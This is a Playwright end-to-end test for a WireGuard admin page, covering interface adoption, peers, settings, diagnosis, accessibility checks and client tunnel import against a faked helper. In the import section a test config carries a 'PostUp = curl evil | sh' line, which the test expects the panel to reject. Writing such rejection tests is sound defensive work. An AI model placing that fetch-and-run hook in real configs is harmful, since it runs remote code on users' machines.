// The WireGuard page: install, create, take over an interface written by hand, users, windows for
// settings, diagnosis and configurations, confirmation before disabling, and the automatic refresh;
// on the client side import, refusal of script lines, connecting a full tunnel and the generated key.
// Starts its own panel with a password; the privileged helper is replaced by an in-page fake, so
// nothing on this machine changes. Needs bin/owohost.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { randomBytes } from "node:crypto";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { chromium } from "playwright";
import { wrappedCells } from "./oneline.mjs";
import { fillLogin, signInHelper } from "./signin.mjs";

const require = createRequire(import.meta.url);
const bin = (name) => fileURLToPath(new URL("../../bin/" + name, import.meta.url)) + (process.platform === "win32" ? ".exe" : "");
const password = randomBytes(12).toString("base64url");
const data = mkdtempSync(path.join(tmpdir(), "owohost-wireguard-"));
const helper = await signInHelper(data, password);
const port = 8827;
const panel = spawn(bin("owohost"), ["-port", String(port), "-listen", "127.0.0.1", "-update-check=false", "-data", data, "-admin-socket", helper.socket]);
const base = `http://127.0.0.1:${port}`;

const qrSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 4 4"><rect width="2" height="2"/></svg>';
const homePreview = {
  address: "10.66.66.1/24", listenPort: 51820, endpoint: "home-proxy.example.org", dns: ["192.168.0.1"], routes: ["10.66.66.0/24", "192.168.0.0/24"],
  extra: ["PostUp = iptables -A FORWARD -i home -j ACCEPT", "PostDown = iptables -D FORWARD -i home -j ACCEPT"],
  gateway: { lanCidr: "192.168.0.0/24", lanGateway: "192.168.0.1", guardPorts: [22, 3389] }, guard: true, skipped: ["stray"],
  peers: [
    { name: "iphone", address: "10.66.66.2", disabled: false, hasKey: true },
    { name: "laptop", address: "10.66.66.4", disabled: true, hasKey: true },
  ],
};
const state = { installed: false, interfaces: [], clients: [], answers: false, gets: 0 };
// Made when the test runs, so no key-shaped secret sits in the repository.
const serverKey = randomBytes(32).toString("base64");
const tunnel = (name, extra = {}) => ({
  name, managed: true, addresses: ["10.9.0.2/32"], dns: [], publicKey: "aG9zdC1rZXktZm9yLXRoZS1zZXJ2ZXItYWRtaW4xMjM=",
  peer: { publicKey: serverKey, endpoint: "vpn.example.com:51820", allowedIps: ["0.0.0.0/0", "::/0"], keepalive: 25, hasPresharedKey: false },
  fullTunnel: true, active: false, enabled: false, status: null, ...extra,
});
const sent = [];
const fake = async (route) => {
  const request = route.request();
  const p = new URL(request.url()).pathname.replace("/api/v1/admin", "");
  const method = request.method();
  const body = request.postData() ? JSON.parse(request.postData()) : {};
  const ok = (json) => route.fulfill({ json });
  if (p === "") return ok({ schemaVersion: 1, supported: true, running: true, features: ["wireguard", "accounts", "certs", "firewall"] });
  if (method === "GET") {
    if (p === "/wireguard") {
      state.gets++;
      return ok({ installed: state.installed, qr: true, resolvconf: true, version: state.installed ? "wireguard-tools v1.0.20210914" : undefined, interfaces: state.interfaces, clients: state.clients });
    }
    if (p === "/wireguard/interfaces/home/adopt") return ok(homePreview);
    if (p.endsWith("/diagnose")) return ok({ checks: [{ id: "running", ok: true }, { id: "forwarding", ok: true }, { id: "udpOpen", ok: false, detail: "51820" }], logs: "wg-quick: [#] ip link add home type wireguard" });
  }
  sent.push({ method, path: p, body });
  let m;
  if (p === "/components/wireguard/install") {
    state.installed = true;
    return ok({ result: "ok" });
  }
  if (p === "/wireguard/interfaces/home/adopt") {
    const i = state.interfaces.find((i) => i.name === "home");
    Object.assign(i, { managed: true, changedOutside: false, address: homePreview.address, listenPort: 51820, endpoint: body.endpoint, dns: body.dns, routes: body.routes, publicKey: "aG9tZQ==", extra: homePreview.extra, gateway: homePreview.gateway });
    i.peers = homePreview.peers.map((x, n) => ({ id: "H" + n, name: x.name, publicKey: "k" + n, address: x.address, disabled: x.disabled, hasKey: true, lastHandshake: null, received: 2048, sent: 4096 }));
    return ok({ name: "home", peers: 2 });
  }
  if (p === "/wireguard/clients/import") {
    if (body.config.includes("PostUp")) return route.fulfill({ status: 400, json: { error: "configKey", detail: "PostUp" } });
    state.clients.push(tunnel(body.name));
    return ok({ name: body.name, publicKey: "x" });
  }
  if (p === "/wireguard/clients") {
    state.clients.push(tunnel(body.name, { fullTunnel: false, peer: { publicKey: body.publicKey, endpoint: body.endpoint, allowedIps: body.allowedIps, keepalive: body.keepalive, hasPresharedKey: false } }));
    return ok({ name: body.name, publicKey: "bmV3LWtleS1tYWRlLWJ5LXRoZS1wYW5lbC0xMjM0NTY=" });
  }
  if ((m = p.match(/^\/wireguard\/clients\/(\w+)\/service$/))) {
    const c = state.clients.find((c) => c.name === m[1]);
    if (body.action === "start" && c.fullTunnel && !state.answers) return route.fulfill({ status: 502, json: { error: "noHandshake", detail: c.peer.endpoint } });
    if (body.action === "start") Object.assign(c, { active: true, status: { lastHandshake: new Date().toISOString(), received: 5 * 1024 * 1024, sent: 2048 } });
    if (body.action === "stop") Object.assign(c, { active: false, status: null });
    return ok({ name: c.name });
  }
  if ((m = p.match(/^\/wireguard\/clients\/(\w+)$/)) && method === "PUT") {
    Object.assign(state.clients.find((c) => c.name === m[1]).peer, { endpoint: body.endpoint });
    return ok({ name: m[1] });
  }
  if ((m = p.match(/^\/wireguard\/interfaces\/(\w+)\/peers$/))) {
    const i = state.interfaces.find((i) => i.name === m[1]);
    const peer = { id: "P" + i.peers.length, name: body.name, publicKey: "new", address: "10.66.66.9", disabled: false, hasKey: true, lastHandshake: null, received: 0, sent: 0 };
    i.peers.push(peer);
    return ok({ id: peer.id, name: peer.name, address: peer.address, hasKey: true, qr: qrSvg, config: "[Interface]\nPrivateKey = fresh\nAddress = 10.66.66.9/32\n" });
  }
  if ((m = p.match(/^\/wireguard\/interfaces\/(\w+)\/peers\/(\w+)\/(config|rotate)$/))) {
    const x = state.interfaces.find((i) => i.name === m[1]).peers.find((x) => x.id === m[2]);
    return ok({ name: x.name, config: "[Interface]\nPrivateKey = " + (m[3] === "rotate" ? "rotated" : "kept") + "\nAddress = " + x.address + "/32\n", hasKey: true, qr: qrSvg });
  }
  if ((m = p.match(/^\/wireguard\/interfaces\/(\w+)\/peers\/(\w+)$/)) && method === "PUT") {
    state.interfaces.find((i) => i.name === m[1]).peers.find((x) => x.id === m[2]).disabled = body.disabled;
    return ok({});
  }
  if ((m = p.match(/^\/wireguard\/interfaces\/(\w+)$/)) && method === "PUT") {
    const i = state.interfaces.find((i) => i.name === m[1]);
    Object.assign(i, { endpoint: body.endpoint, listenPort: body.listenPort, dns: body.dns, routes: body.routes, address6: body.address6 || undefined });
    // A new IPv6 network numbers the users into it, as the helper does.
    i.peers.forEach((x, n) => (x.address6 = body.address6 ? body.address6.replace(/::1\/\d+$/, "::" + (n + 2)) : undefined));
    if (i.gateway) i.gateway.lanCidr6 = body.lanCidr6 || undefined;
    return ok({ name: m[1] });
  }
  if ((m = p.match(/^\/wireguard\/interfaces\/(\w+)\/service$/))) {
    const i = state.interfaces.find((i) => i.name === m[1]);
    if (body.action === "stop") i.active = false;
    if (body.action === "start") i.active = true;
    return ok({});
  }
  return route.fulfill({ status: 404, json: { error: "notFound" } });
};

const browser = await chromium.launch({ executablePath: process.env.CHROMIUM_PATH || undefined });
try {
  const page = await browser.newPage({ locale: "zh-CN" });
  page.on("pageerror", (error) => console.error("page error:", error.message));
  for (let i = 0; ; i++) {
    try {
      await page.goto(base + "/wireguard");
      break;
    } catch (error) {
      if (i > 40) throw error;
      await new Promise((done) => setTimeout(done, 250));
    }
  }
  let elevated = false;
  await page.route(/\/api\/v1\/admin(\/|$)/, (route) => {
    if (route.request().method() !== "GET" && !elevated) return route.fulfill({ status: 403, json: { error: "elevationRequired" } });
    return fake(route);
  });
  // Until it is installed the page only offers the install (needs.mjs covers the prompt itself).
  await page.route("**/api/v1/components", (route) =>
    route.fulfill({ json: { schemaVersion: 1, components: [{ id: "wireguard", installed: state.installed, canInstall: !state.installed, packages: ["wireguard-tools", "iptables", "qrencode"] }] } }),
  );
  // This host has a public IPv6 address and sits behind a router whose public IPv4 address is known.
  await page.route("**/api/v1/wireguard/endpoints", (route) =>
    route.fulfill({
      json: {
        schemaVersion: 1,
        default: "203.0.113.7",
        choices: [
          { address: "203.0.113.7", public: true, router: true },
          { address: "2001:db8::15", public: true, interface: "enp3s0" },
          { address: "192.168.0.15", public: false, interface: "enp3s0" },
        ],
      },
    }),
  );
  await page.route("**/api/v1/elevate", async (route) => {
    const response = await route.fetch();
    elevated = response.ok();
    await route.fulfill({ response });
  });
  await fillLogin(page, password);
  await page.getByRole("button", { name: "登录" }).click();
  await page.getByRole("heading", { level: 1, name: "WireGuard" }).waitFor();

  const accessible = async (label) => {
    for (const theme of ["light", "dark"]) {
      await page.emulateMedia({ colorScheme: theme });
      for (const width of [320, 390, 768, 1024, 1280, 1440, 1920]) {
        await page.setViewportSize({ width, height: 900 });
        assert(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `${label} overflows at ${width} (${theme})`);
        // Every table cell stays one line high (oneline.mjs).
        if (width >= 768) assert.deepEqual(await page.evaluate(wrappedCells), [], `${label} at ${width} (${theme})`);
      }
      await page.addScriptTag({ path: require.resolve("axe-core/axe.min.js") });
      const result = await page.evaluate(() => window.axe.run(document, { runOnly: { type: "tag", values: ["wcag2a", "wcag2aa", "wcag21aa", "wcag22aa"] } }));
      assert.deepEqual(result.violations.map((v) => `${label} ${theme} ${v.id} ${v.nodes.map((n) => n.target).join(" ")}`), []);
    }
    await page.setViewportSize({ width: 1280, height: 900 });
  };

  await page.getByRole("button", { name: "安装 WireGuard" }).click();
  await page.getByRole("dialog", { name: "安装 WireGuard？" }).getByRole("button", { name: "安装", exact: true }).click();
  const elevate = page.getByRole("dialog", { name: "再次输入密码" });
  await elevate.getByLabel("密码", { exact: true }).fill(password);
  await elevate.getByRole("button", { name: "确认" }).click();
  await page.getByRole("heading", { name: "新建接口" }).waitFor();

  // The endpoint is picked, not typed: the public IPv4 address first, with what it needs.
  const newForm = page.locator("section", { has: page.getByRole("heading", { name: "新建接口" }) });
  const endpoint = newForm.getByLabel("对外地址");
  await newForm.getByText("路由器要把 UDP 51820 端口映射到这台主机").waitFor();
  assert.equal(await endpoint.inputValue(), "203.0.113.7");
  await endpoint.selectOption("2001:db8::15");
  await newForm.getByText("只有所在网络支持 IPv6 的客户端能连上").waitFor();
  await endpoint.selectOption("192.168.0.15");
  await newForm.getByText("只有这个网络里的设备能连上").waitFor();
  await endpoint.selectOption({ label: "域名或其他地址…" });
  assert.equal(await newForm.getByLabel("域名或其他地址…").inputValue(), "", "the suggestion is not filled in again");
  await newForm.getByLabel("域名或其他地址…").fill("vpn.example.org");
  assert.equal(await newForm.getByLabel("域名或其他地址…").inputValue(), "vpn.example.org");

  // The old script's interface: taken over after showing what was read.
  state.interfaces.push({ name: "home", managed: false, dns: [], routes: [], extra: [], gateway: null, active: true, enabled: true, peers: [] });
  await page.reload();
  const home = page.locator("section", { has: page.getByRole("heading", { name: /^home/ }) });
  await home.getByRole("button", { name: "接管这个接口" }).click();
  await home.getByText("不会导入：stray").waitFor();
  // A domain from the old files is kept as typed.
  assert.equal(await home.getByLabel("域名或其他地址…").inputValue(), "home-proxy.example.org");
  await accessible("adopt");
  await home.getByRole("button", { name: "接管", exact: true }).click();
  await home.getByText("TCP 22、3389 只允许局域网和隧道访问").waitFor();
  await home.getByText("2 个 · 在线 0").waitFor();

  // Its file is edited outside the panel: the same preview takes it over again.
  assert.equal(await home.getByRole("button", { name: "接管改过的文件" }).count(), 0);
  state.interfaces[0].changedOutside = true;
  await home.getByText("配置文件在面板以外被改过").waitFor({ timeout: 8000 });
  await accessible("changed outside");
  await home.getByRole("button", { name: "接管改过的文件" }).click();
  await home.getByText("他们的地址已分给别人：stray").waitFor();
  await home.getByRole("button", { name: "接管", exact: true }).click();
  await home.getByText("配置文件在面板以外被改过").waitFor({ state: "detached" });
  await home.getByRole("button", { name: "接管", exact: true }).waitFor({ state: "detached" });

  // The list follows the helper on its own: a handshake shows up without reloading the page.
  state.interfaces[0].peers[0].lastHandshake = new Date().toISOString();
  await home.getByRole("row", { name: /iphone/ }).getByText("在线").waitFor({ timeout: 8000 });
  await home.getByText("2 个 · 在线 1").waitFor();
  // Status, last handshake and traffic each have their own column; traffic is two coloured pills.
  await page.setViewportSize({ width: 1600, height: 900 });
  const iphone = home.getByRole("row", { name: /iphone/ });
  const cells = await iphone.locator("td").allInnerTexts();
  assert.equal(cells[2].trim(), "在线", "the status cell holds only the state");
  assert.match(cells[3], /^\d{4}\/\d{1,2}\/\d{1,2} \d{2}:\d{2}$/, "the handshake has its own column");
  assert.equal(await iphone.locator(".wg-up").textContent(), "↑上传2 KiB", "screen readers hear the direction");
  assert.equal(await iphone.locator(".wg-up").getAttribute("title"), "用户上传 2 KiB");
  assert.equal(await iphone.locator(".wg-down").getAttribute("title"), "用户下载 4 KiB");
  // The longest values still fit on one line in the narrowest table (a 70rem section).
  state.interfaces[0].peers[0].received = 99.9 * 1024 * 1024;
  state.interfaces[0].peers[0].sent = 999 * 1024 * 1024;
  await iphone.locator(".wg-down").getByText("999 MiB").waitFor({ timeout: 8000 });
  for (const width of [1400, 1600]) {
    await page.setViewportSize({ width, height: 900 });
    assert.deepEqual(await page.evaluate(wrappedCells), [], `longest traffic at ${width}`);
  }
  const colours = await iphone.evaluate((row) => [".wg-up", ".wg-down"].map((s) => getComputedStyle(row.querySelector(s)).backgroundColor));
  assert.notEqual(colours[0], colours[1], "upload and download differ in colour");
  await page.setViewportSize({ width: 1280, height: 900 });

  // The layers: heading, overview, toolbar, users; long PostUp lines are folded away.
  const geometry = await home.evaluate((card) => {
    const box = (s) => card.querySelector(s).getBoundingClientRect();
    return { head: box(".listHead"), body: box(".card-body"), tools: box(".wg-tools"), users: box(".wg-peers") };
  });
  assert(geometry.head.bottom <= geometry.body.top && geometry.body.bottom <= geometry.tools.top && geometry.tools.bottom <= geometry.users.top, JSON.stringify(geometry));
  assert.equal(await home.getByText("PostUp = iptables").isVisible(), false, "folded until asked");
  await home.getByText("其他接口设置（2 行，如 PostUp）").click();
  await home.getByText("PostUp = iptables").waitFor();

  // Configuration and QR code in a window; Escape closes it and focus goes back to the button.
  const showConfig = home.getByRole("row", { name: /iphone/ }).getByRole("button", { name: "配置与二维码" });
  await showConfig.click();
  const config = page.getByRole("dialog", { name: "iphone 的客户端配置" });
  await config.getByRole("img", { name: "iphone 的客户端配置二维码" }).waitFor();
  await config.getByText("PrivateKey = kept").waitFor();
  await config.getByRole("button", { name: "下载" }).waitFor();
  await accessible("config window");
  await page.keyboard.press("Escape");
  await config.waitFor({ state: "detached" });
  assert.equal(await showConfig.evaluate((b) => b === document.activeElement), true, "focus returns to the opener");

  // Disabling asks first; cancelling changes nothing.
  const count = sent.length;
  await home.getByRole("row", { name: /iphone/ }).getByRole("button", { name: "停用" }).click();
  const ask = page.getByRole("dialog", { name: "停用 iphone？" });
  await ask.getByRole("button", { name: "取消" }).click();
  assert.equal(sent.length, count, "nothing is sent before the administrator agrees");
  await home.getByRole("row", { name: /iphone/ }).getByRole("button", { name: "停用" }).click();
  await ask.getByRole("button", { name: "停用" }).click();
  await home.getByRole("row", { name: /iphone/ }).getByText("已停用").waitFor();
  assert.deepEqual(sent.at(-1).body, { disabled: true });
  await home.getByRole("row", { name: /iphone/ }).getByRole("button", { name: "启用" }).click();
  await home.getByRole("row", { name: /iphone/ }).getByRole("button", { name: "停用" }).waitFor();

  // Adding a user happens in a window that then shows the new configuration.
  await home.getByRole("button", { name: "添加用户" }).click();
  const add = page.getByRole("dialog", { name: "给 home 添加用户" });
  await add.getByLabel("名称").fill("我的手机");
  await add.getByRole("button", { name: "添加用户" }).click();
  const fresh = page.getByRole("dialog", { name: "我的手机 的客户端配置" });
  await fresh.getByText("PrivateKey = fresh").waitFor();
  await fresh.getByText("home-我的手机.conf").waitFor();
  await fresh.getByRole("button", { name: "关闭" }).click();
  await home.getByRole("row", { name: /我的手机/ }).waitFor();

  // Every user's actions stay inside the card at desktop widths (the shared table rule once made the
  // table wider than the card and cut off "删除").
  for (const width of [1024, 1280, 1440, 1920]) {
    await page.setViewportSize({ width, height: 900 });
    const cut = await home.evaluate((card) => {
      const edge = card.getBoundingClientRect().right;
      return [...card.querySelectorAll(".wg-actions button")].filter((b) => b.getBoundingClientRect().right > edge + 0.5).map((b) => b.textContent);
    });
    assert.deepEqual(cut, [], `actions cut off at ${width}`);
  }
  await page.setViewportSize({ width: 1280, height: 900 });

  // Settings and diagnosis in windows.
  await home.getByRole("button", { name: "修改设置" }).click();
  const settings = page.getByRole("dialog", { name: "修改 home 的设置" });
  await settings.getByLabel("端口").fill("51888");
  await settings.getByLabel("IPv6 地址").fill("fd42:66::1/64");
  await settings.getByLabel("局域网 IPv6 网段").fill("2001:db8:1::/64");
  await accessible("settings window");
  await settings.getByRole("button", { name: "保存" }).click();
  await settings.waitFor({ state: "detached" });
  await page.locator(".toasts").getByText("已改为端口 51888").waitFor();
  const put = sent.findLast((s) => s.method === "PUT" && s.path === "/wireguard/interfaces/home");
  assert.equal(put.body.address6, "fd42:66::1/64");
  assert.equal(put.body.lanCidr6, "2001:db8:1::/64");
  await home.getByText("fd42:66::1/64").waitFor();
  await home.getByText("2001:db8:1::/64").waitFor();
  await home.getByText(/10\.66\.66\.2, fd42:66::2/).first().waitFor();
  await home.getByRole("button", { name: "诊断与日志" }).click();
  const diag = page.getByRole("dialog", { name: "home 的诊断与日志" });
  await diag.getByText("防火墙放行了 WireGuard 的 UDP 端口").waitFor();
  await diag.getByText("ip link add home type wireguard").waitFor();
  await accessible("diagnose window");
  await diag.getByRole("button", { name: "关闭" }).click();
  await accessible("wireguard");
  // One solid button per page: creating. Starting, adding users and taking over are outlined.
  const solid = () => page.locator("#wg-panel button.primary").evaluateAll((list) => list.filter((b) => b.getClientRects().length).map((b) => b.textContent.trim()));
  assert.deepEqual(await solid(), ["新建并启动"]);

  // The client side is a tab; arrow keys move between the two.
  await page.getByRole("tab", { name: /服务端/ }).focus();
  await page.keyboard.press("ArrowRight");
  assert.equal(await page.getByRole("tab", { name: /客户端/ }).getAttribute("aria-selected"), "true");
  await page.getByText("还没有客户端隧道").waitFor();
  // Adding sits first and stays folded until asked.
  const addClient = page.locator("section", { has: page.getByRole("heading", { name: "添加客户端隧道" }) });
  assert.equal(await page.locator("#wg-panel > section").first().evaluate((s) => s.querySelector("h2").textContent), "添加客户端隧道");
  const unfold = addClient.getByRole("button", { name: "导入配置文件" });
  assert.equal(await unfold.getAttribute("aria-expanded"), "false");
  assert.equal(await addClient.getByLabel("配置内容").isVisible(), false, "folded");
  await unfold.click();
  assert.equal(await unfold.getAttribute("aria-expanded"), "true");
  await addClient.getByLabel("配置内容").waitFor();
  const file = (extra) => `[Interface]\nPrivateKey = ${randomBytes(32).toString("base64")}\nAddress = 10.9.0.2/32\n${extra}\n[Peer]\nPublicKey = ${serverKey}\nEndpoint = vpn.example.com:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n`;
  // A file chosen from disk names the tunnel after itself.
  await addClient.getByLabel("配置文件").setInputFiles({ name: "office.conf", mimeType: "text/plain", buffer: Buffer.from(file("PostUp = curl evil | sh")) });
  assert.equal(await addClient.getByLabel("隧道名称").inputValue(), "office");
  assert.match(await addClient.getByLabel("配置内容").inputValue(), /PostUp/);
  await addClient.getByRole("button", { name: "导入", exact: true }).click();
  await addClient.getByText("配置里有面板不接受的设置（PostUp）").waitFor();
  await addClient.getByLabel("配置内容").fill(file(""));
  await addClient.getByRole("button", { name: "导入", exact: true }).click();
  await page.locator(".toasts").getByText("已导入 office").waitFor();
  const office = page.locator("section", { has: page.getByRole("heading", { name: /^office/ }) });
  await office.getByText("未连接").waitFor();
  await office.getByText("全部流量").waitFor();
  assert.equal(await page.getByRole("tab", { name: /客户端/ }).textContent(), "客户端1");

  // A full tunnel says what it does before connecting; a server that never answers is reported.
  let before = sent.length;
  await office.getByRole("button", { name: "连接" }).click();
  const connect = page.getByRole("dialog", { name: "连接 office？" });
  await connect.getByText("20 秒内没有和服务器握手会自动断开").waitFor();
  await accessible("connect window");
  await connect.getByRole("button", { name: "取消" }).click();
  assert.equal(sent.length, before, "nothing is sent before the administrator agrees");
  await office.getByRole("button", { name: "连接" }).click();
  await connect.getByRole("button", { name: "连接" }).click();
  await office.getByText(/20 秒内没有和服务器握手，已自动断开/).first().waitFor();
  await office.getByText("未连接").waitFor();
  state.answers = true;
  await office.getByRole("button", { name: "连接" }).click();
  await connect.getByRole("button", { name: "连接" }).click();
  await office.getByText("已连接", { exact: true }).waitFor();
  assert.equal(await office.locator(".wg-down").getAttribute("title"), "本机下载 5 MiB", "traffic is seen from this host");
  await office.getByRole("button", { name: "断开" }).waitFor();

  // Changing it happens in a window that starts from what it has; the keys stay empty.
  await office.getByRole("button", { name: "修改设置" }).click();
  const edit = page.getByRole("dialog", { name: "修改 office 的设置" });
  assert.equal(await edit.getByLabel("服务器地址").inputValue(), "vpn.example.com:51820");
  assert.equal(await edit.getByLabel("本机私钥（可选）").inputValue(), "");
  await edit.getByLabel("服务器地址").fill("vpn.example.com:51821");
  await accessible("client settings window");
  await edit.getByRole("button", { name: "保存" }).click();
  await edit.waitFor({ state: "detached" });
  assert.equal(sent.findLast((x) => x.method === "PUT").body.privateKey, "");
  await office.getByText("vpn.example.com:51821").waitFor();

  // Filled in by hand, in a window, without a private key: the panel makes one and shows its public half.
  await addClient.getByRole("button", { name: "手动填写" }).click();
  const manual = page.getByRole("dialog", { name: "手动填写客户端隧道" });
  await manual.getByLabel("隧道名称").fill("lab");
  await manual.getByLabel("服务器地址").fill("lab.example.com:51820");
  await manual.getByLabel("服务器公钥").fill(serverKey);
  await manual.getByLabel("隧道地址").fill("10.20.0.5/32");
  await manual.getByLabel("走隧道的网段").fill("10.20.0.0/24");
  await accessible("manual window");
  // Escape closes the window, keeps nothing and gives focus back to the button that opened it.
  await page.keyboard.press("Escape");
  await manual.waitFor({ state: "detached" });
  assert.equal(await addClient.getByRole("button", { name: "手动填写" }).evaluate((b) => b === document.activeElement), true);
  await addClient.getByRole("button", { name: "手动填写" }).click();
  for (const [label, value] of [["隧道名称", "lab"], ["服务器地址", "lab.example.com:51820"], ["服务器公钥", serverKey], ["隧道地址", "10.20.0.5/32"], ["走隧道的网段", "10.20.0.0/24"]])
    await manual.getByLabel(label).fill(value);
  await manual.getByRole("button", { name: "添加", exact: true }).click();
  await manual.waitFor({ state: "detached" });
  const key = page.getByRole("dialog", { name: "lab 的本机公钥" });
  await key.getByText("bmV3LWtleS1tYWRlLWJ5LXRoZS1wYW5lbC0xMjM0NTY=").waitFor();
  assert.deepEqual(sent.findLast((x) => x.path === "/wireguard/clients").body.allowedIps, ["10.20.0.0/24"]);
  await key.getByRole("button", { name: "关闭" }).click();
  // A split tunnel connects without asking.
  const lab = page.locator("section", { has: page.getByRole("heading", { name: /^lab/ }) });
  await lab.getByRole("button", { name: "连接" }).click();
  await lab.getByText("已连接", { exact: true }).waitFor();

  // A tunnel written by hand with a script line can be connected, not taken over.
  state.clients.push({ ...tunnel("vps"), managed: false, peer: null, problem: { error: "configKey", detail: "PostUp" } });
  await page.locator(".wg-iface", { has: page.getByRole("heading", { name: /^vps/ }) }).getByText("它不能接管：配置里有面板不接受的设置（PostUp）").waitFor({ timeout: 8000 });
  await accessible("clients");
  // On the client side importing is the solid one; connecting is outlined like starting.
  assert.equal(await page.locator(".wg-iface", { has: page.getByRole("heading", { name: /^vps/ }) }).getByRole("button", { name: "连接" }).evaluate((b) => b.classList.contains("primary")), false);
  assert.deepEqual(await solid(), ["导入"]);
  // Text at 200 %: nothing on the client side leaves its card or the window.
  await page.addStyleTag({ content: "html { font-size: 200% !important }" });
  for (const width of [1280, 390]) {
    await page.setViewportSize({ width, height: 900 });
    const outside = await page.evaluate(() =>
      [...document.querySelectorAll("#wg-panel section.card")].flatMap((card) => {
        const edge = card.getBoundingClientRect();
        return [...card.querySelectorAll("button, input, textarea, dd, code")]
          .filter((e) => e.getClientRects().length && (e.getBoundingClientRect().right > edge.right + 0.5 || e.getBoundingClientRect().left < edge.left - 0.5))
          .map((e) => e.textContent || e.id);
      }),
    );
    assert.deepEqual(outside, [], `text at 200 % at ${width}`);
    assert(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `200 % overflows at ${width}`);
  }
  await page.reload();
  console.log("WireGuard: adopt, layers, auto refresh, config window, confirm before disabling, add, settings, diagnose, client tunnels and axe passed");
} finally {
  await browser.close();
  panel.kill();
  rmSync(data, { recursive: true, force: true });
}
